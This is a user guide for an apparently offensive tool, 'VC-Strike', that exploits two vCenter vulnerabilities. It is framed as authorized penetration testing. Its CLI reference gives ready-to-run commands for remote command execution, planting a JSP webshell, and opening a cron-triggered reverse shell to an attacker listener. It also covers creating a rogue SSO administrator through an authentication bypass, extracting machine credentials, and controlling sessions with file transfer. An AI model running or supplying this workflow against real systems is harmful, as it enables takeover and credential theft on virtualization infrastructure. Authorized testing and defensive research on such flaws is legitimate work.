# VC-Strike User Guide

> Use only for penetration testing, vulnerability validation, or defensive research covered by written authorization.

## Contents

- [Installation and self-test](#installation-and-self-test)
- [GUI overview](#gui-overview)
- [CLI reference](#cli-reference)
- [Session console](#session-console)
- [Typical workflow](#typical-workflow)
- [FAQ](#faq)

## Installation and self-test

VC-Strike requires Python 3.8 or later and uses only the Python standard library. The GUI requires Tkinter. It is included with the standard Windows and macOS Python distributions; on Linux, install the platform's `python3-tk` package.

```bash
python -m vcstrike selftest
python vc-strike.py
python -m vcstrike --help
```

Do not use the tool if the offline AES, BER, or SRP self-tests fail.

## GUI overview

The GUI provides nine tabs, a status indicator, and a persistent log panel:

1. **Targets & Discovery:** add or import targets, run batch discovery, export CSV, and select the current target.
2. **CVE-2026-59310:** configure syslog and VAMI transport, run non-destructive validation, review messages, retrieve approved command output, and register cleanup artifacts.
3. **CVE-2026-59309:** select LDAP transport and identity, discover SRP, validate the behavior, inspect users and groups, and perform authorized assessment-account operations.
4. **Sessions:** manage listeners and active callback sessions; use the interactive terminal and audited transfer controls.
5. **Post-assessment:** collect system, machine-account, SSO-domain, network, service, scheduled-task, and IOC evidence.
6. **Cleanup:** review registered actions, generate cleanup commands, and remove assessment artifacts.
7. **Detection & Hardening:** copy defender checks, IOCs, and mitigations.
8. **Guided Assessment:** run the authorized end-to-end workflow, verify the assessment account, optionally collect inventory, and export a Markdown report.
9. **vSphere Inventory:** use an authorized SSO account for read-only inventory and guarded single-VM operations.

## CLI reference

Use either:

```bash
python -m vcstrike <command>
python vc-strike.py <command>
```

For the 59310 commands, `--port` is the syslog port and `--proto` is one of `udp`, `tcp`, or `tls`. For 59309 commands, `--port` is an LDAP/vmdird port such as 389, 636, or 2020.

### scan — batch discovery

```bash
python -m vcstrike scan 10.0.0.1,10.0.0.2 --out results.csv \
    --proxy http://127.0.0.1:7897 --timeout 6

python -m vcstrike scan @targets.txt --out results.csv
```

Discovery checks exposed services, REST version information, and advertised LDAP mechanisms. It does not exploit the target.

### check59310 — non-destructive file-write validation

```bash
python -m vcstrike check59310 10.0.0.1 \
    --port 514 --proto udp --name assessment
```

The check attempts to create a marker similar to:

```text
/tmp/cve59310_check_<name>-syslog.log
```

UDP does not return an application response. Verify the marker on the target through an authorized administrative channel and remove it after the test.

### write59310 — controlled file-write validation

```bash
python -m vcstrike write59310 10.0.0.1 \
    --path /tmp/assessment-marker \
    --content 'authorized_validation' \
    --vector app
```

Use a harmless path and content agreed in the rules of engagement.

### exec59310 — controlled command validation

```bash
python -m vcstrike exec59310 10.0.0.1 \
    -c 'id; cat /etc/vmware-release' \
    --vami-port 5480 --wait 240
```

The default mode retrieves output through the VAMI static directory. Commands must be one line. The default Base64 wrapper helps avoid shell-quoting errors; `--no-b64` disables it.

To stage the output on the target without HTTP retrieval:

```bash
python -m vcstrike exec59310 10.0.0.1 -c 'id' --mode plain
```

### webshell — controlled JSP assessment endpoint

```bash
python -m vcstrike webshell 10.0.0.1 --name assessment123
```

The generated endpoint follows the form:

```text
https://10.0.0.1/statsreport/assessment123.jsp?c=id
```

The statsreport application may require authentication. Register and remove every deployed artifact.

### revshell — callback session

```bash
python -m vcstrike revshell 10.0.0.1 \
    --lhost 10.0.0.5 --lport 4444 --method bash
```

The one-time cron entry normally runs on the next minute boundary. Confirm that callback activity, ports, and listener hosts are explicitly approved.

### check59309 — SRP discovery and validation

```bash
# Discovery only
python -m vcstrike check59309 10.0.0.1

# Protocol validation plus a read-only check
python -m vcstrike check59309 10.0.0.1 --bypass
```

Optional parameters include:

```text
--port 389|636|2020
--tls
--identity administrator@vsphere.local
--policy auto|full|plain
```

A response containing `Illegal value for 'A' (A mod N == 0)` indicates that the target rejected the invalid public value.

### ldap59309 — authorized SSO directory operations

```bash
python -m vcstrike ldap59309 10.0.0.1 enum-users
python -m vcstrike ldap59309 10.0.0.1 admins
python -m vcstrike ldap59309 10.0.0.1 add-admin \
    --user assessment_user --pass 'Use-A-Unique-Test-Password'
python -m vcstrike ldap59309 10.0.0.1 search \
    --filter '(cn=*)' --scope sub
```

Create or modify accounts only when the rules of engagement explicitly authorize directory changes. Record the DN and remove or restore every affected object.

### postex — evidence collection

```bash
python -m vcstrike postex 10.0.0.1 sysinfo
python -m vcstrike postex 10.0.0.1 machine-creds
python -m vcstrike postex 10.0.0.1 sso-domain
python -m vcstrike postex 10.0.0.1 net
python -m vcstrike postex 10.0.0.1 cron
python -m vcstrike postex 10.0.0.1 vmware
python -m vcstrike postex 10.0.0.1 ioc
```

Collected credentials and output are sensitive assessment evidence. Store and transmit them according to the engagement's evidence-handling requirements.

### chain — guided assessment

```bash
python -m vcstrike chain 10.0.0.1 \
    --user assessment_user \
    --pass 'Use-A-Unique-Test-Password' \
    --report assessment.md
```

The guided workflow performs discovery, controlled 59310 validation, evidence collection, directory-access validation, authorized account creation and verification, optional read-only vSphere inventory, cleanup registration, and report generation.

Useful controls include:

```text
--skip-59310
--skip-59309
--no-inventory
--report <path>
--proto <udp|tcp|tls>
--port <syslog-port>
--vami-port <port>
--wait <seconds>
--proxy <url>
```

The verified account may be stored in `vc-strike-accounts.json` beside the executable. This file is plaintext and must be protected or removed after the assessment.

### mgmt — read-only vSphere inventory

```bash
python -m vcstrike mgmt 10.0.0.1 \
    --user 'assessment_user@vsphere.local' --pass '...'
```

This command uses the official REST API over port 443 to collect VM, host, datastore, cluster, and network information with an existing valid account.

### vops — guarded single-VM operations

```bash
python -m vcstrike vops 10.0.0.1 \
    --user 'assessment_user@vsphere.local' --pass '...' \
    --action vms

python -m vcstrike vops 10.0.0.1 \
    --user 'assessment_user@vsphere.local' --pass '...' \
    --action detail --vm vm-1234
```

Supported actions include read-only inventory, details, disks, snapshots, and guarded power operations. OVA export requires a local VMware OVF Tool installation and an output directory. The tool does not implement bulk or deletion operations.

## Session console

Start listeners:

```bash
python -m vcstrike listen --ports 4444,8443
```

Console commands:

```text
sessions
listeners
use <id>
back
exec <id> <command>
upload <id> <local> <remote>
download <id> <remote> <local>
close <id>
exit
```

The session reader normalizes line endings and removes common ANSI terminal sequences. A disconnected session does not automatically reconnect. Re-establishing a callback creates a new assessment artifact and must remain within the approved scope.

## Typical workflow

```text
Confirm written authorization
  → run offline self-test
  → discover target exposure
  → perform agreed non-destructive validation
  → collect minimum necessary evidence
  → verify impact with controlled actions
  → restore or remove assessment changes
  → archive sanitized logs and report
```

## FAQ

### Why did `check59310` return no target response?

UDP is connectionless and the service does not send an application response. Sending the message successfully does not prove vulnerability. Verify the marker through an authorized administrative channel.

### Why does `exec59310` time out?

Check whether VAMI on port 5480 is reachable, whether the target is patched, whether crond is running, and whether the output path is readable. Cron execution occurs on minute boundaries.

### Why does 59309 validation report that no supported security layer can be negotiated?

The server may require algorithms or options not implemented by the tool. If the server does not mandate a layer, `--policy plain` may work on an appropriately protected management network. Otherwise, stop rather than weakening the target configuration.

### Why does an LDAP filter fail?

The built-in parser supports simple equality filters. Use a single condition such as `(cn=a*)`, then perform additional filtering locally.

### Why has a callback not arrived?

Wait through one or two cron minute boundaries, confirm reverse routing to the listener, verify the local firewall, and try the approved alternative method if appropriate.

### Why does a statsreport endpoint return 401 or 403?

The application may require an authenticated SSO session. Use an account authorized for the assessment or choose a different evidence path.

### Why does the source contain SHA-1 and AES-OFB?

They reproduce the assessed protocol's fixed cryptographic construction. They are not used to protect operator data.
